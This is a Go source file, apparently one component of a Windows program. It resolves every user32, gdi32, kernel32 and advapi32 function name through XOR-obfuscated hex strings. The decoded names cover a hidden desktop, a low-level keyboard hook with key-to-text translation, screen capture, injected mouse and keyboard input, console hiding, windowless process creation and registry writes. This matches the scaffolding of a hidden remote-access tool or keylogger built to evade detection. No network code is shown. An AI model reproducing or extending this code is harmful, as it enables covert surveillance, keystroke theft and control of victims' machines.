package x

import (
	"encoding/hex"
	"syscall"
)

var (
	user32   = syscall.NewLazyDLL("user32.dll")
	gdi32    = syscall.NewLazyDLL("gdi32.dll")
	kernel32 = syscall.NewLazyDLL("kernel32.dll")
	advapi32 = syscall.NewLazyDLL("advapi32.dll")

	createDesktopW      = user32.NewProc(dq("7445525643527352445c43584760"))
	setThreadDesktop    = user32.NewProc(dq("645243635f455256537352445c435847"))
	closeDesktop        = user32.NewProc(dq("745b5844527352445c435847"))
	getDC               = user32.NewProc(dq("7052437374"))
	releaseDC           = user32.NewProc(dq("65525b525644527374"))
	getSystemMetrics    = user32.NewProc(dq("705243644e4443525a7a5243455e5444"))
	vkKeyScanW          = user32.NewProc(dq("615c7c524e6454565960"))
	sendInput           = user32.NewProc(dq("645259537e59474243"))
	sendMessageTimeoutW = user32.NewProc(dq("645259537a524444565052635e5a5258424360"))
	setWindowsHookExW   = user32.NewProc(dq("645243605e59535840447f58585c724f60"))
	unhookWindowsHookEx = user32.NewProc(dq("62595f58585c605e59535840447f58585c724f"))
	callNextHookEx      = user32.NewProc(dq("74565b5b79524f437f58585c724f"))
	getMessageW         = user32.NewProc(dq("7052437a52444456505260"))
	translateMessage    = user32.NewProc(dq("63455659445b5643527a524444565052"))
	dispatchMessageW    = user32.NewProc(dq("735e44475643545f7a52444456505260"))
	toUnicodeEx         = user32.NewProc(dq("635862595e54585352724f"))

	freeConsole      = kernel32.NewProc(dq("7145525274585944585b52"))
	getModuleHandleW = kernel32.NewProc(dq("7052437a5853425b527f5659535b5260"))
	createProcessW   = kernel32.NewProc(dq("7445525643526745585452444460"))
	terminateProcess = kernel32.NewProc(dq("6352455a5e5956435267455854524444"))

	createCompatibleDC     = gdi32.NewProc(dq("74455256435274585a4756435e555b527374"))
	createCompatibleBitmap = gdi32.NewProc(dq("74455256435274585a4756435e555b52755e435a5647"))
	selectObject           = gdi32.NewProc(dq("64525b52544378555d525443"))
	bitBlt                 = gdi32.NewProc(dq("755e43755b43"))
	getDIBits              = gdi32.NewProc(dq("705243737e755e4344"))
	deleteObject           = gdi32.NewProc(dq("73525b52435278555d525443"))
	deleteDC               = gdi32.NewProc(dq("73525b5243527374"))

	regCreateKeyExW  = advapi32.NewProc(dq("6552507445525643527c524e724f60"))
	regQueryValueExW = advapi32.NewProc(dq("655250664252454e61565b4252724f60"))
	regSetValueExW   = advapi32.NewProc(dq("65525064524361565b4252724f60"))
)

const (
	genericAll           = 0x10000000
	smCXScreen           = 0
	smCYScreen           = 1
	srcCopy              = 0x00cc0020
	dibRGBColors         = 0
	inputMouse           = 0
	inputKeyboard        = 1
	mouseMove            = 0x0001
	mouseAbsolute        = 0x8000
	mouseLeftDown        = 0x0002
	mouseLeftUp          = 0x0004
	mouseRightDown       = 0x0008
	mouseRightUp         = 0x0010
	mouseMiddleDown      = 0x0020
	mouseMiddleUp        = 0x0040
	mouseXDown           = 0x0080
	mouseXUp             = 0x0100
	mouseWheel           = 0x0800
	mouseXButton1        = 1
	mouseXButton2        = 2
	keyEventExtended     = 0x0001
	keyEventKeyUp        = 0x0002
	keyEventUnicode      = 0x0004
	hwndBroadcast        = 0xffff
	wmSettingChange      = 0x001a
	smtoAbortIfHung      = 0x0002
	createNoWindow       = 0x08000000
	createNewGroup       = 0x00000200
	vkLShift             = 0xa0
	startupUseStdHandles = 0x00000100
	waitTimeout          = 0x00000102
	whKeyboardLL         = 13
	wmKeyDown            = 0x0100
	wmKeyUp              = 0x0101
	wmSysKeyDown         = 0x0104
	wmSysKeyUp           = 0x0105
)

type bitmapInfoHeader struct {
	Size          uint32
	Width         int32
	Height        int32
	Planes        uint16
	BitCount      uint16
	Compression   uint32
	SizeImage     uint32
	XPelsPerMeter int32
	YPelsPerMeter int32
	ClrUsed       uint32
	ClrImportant  uint32
}

type mouseInput struct {
	Dx        int32
	Dy        int32
	MouseData uint32
	Flags     uint32
	Time      uint32
	ExtraInfo uintptr
}

type keyboardInput struct {
	Vk        uint16
	Scan      uint16
	Flags     uint32
	Time      uint32
	ExtraInfo uintptr
}

type input struct {
	Type uint32
	Mi   mouseInput
}

type startupInfoW struct {
	Cb            uint32
	Reserved      *uint16
	Desktop       *uint16
	Title         *uint16
	X             uint32
	Y             uint32
	XSize         uint32
	YSize         uint32
	XCountChars   uint32
	YCountChars   uint32
	FillAttribute uint32
	Flags         uint32
	ShowWindow    uint16
	CbReserved2   uint16
	Reserved2     *byte
	StdInput      syscall.Handle
	StdOutput     syscall.Handle
	StdErr        syscall.Handle
}

type processInformation struct {
	Process   syscall.Handle
	Thread    syscall.Handle
	ProcessId uint32
	ThreadId  uint32
}

type kbdHookStruct struct {
	VkCode    uint32
	ScanCode  uint32
	Flags     uint32
	Time      uint32
	ExtraInfo uintptr
}

func dq(s string) string {
	b, _ := hex.DecodeString(s)
	for i := range b {
		b[i] ^= 0x37
	}
	return string(b)
}

func wide(s string) *uint16 {
	p, _ := syscall.UTF16PtrFromString(s)
	return p
}
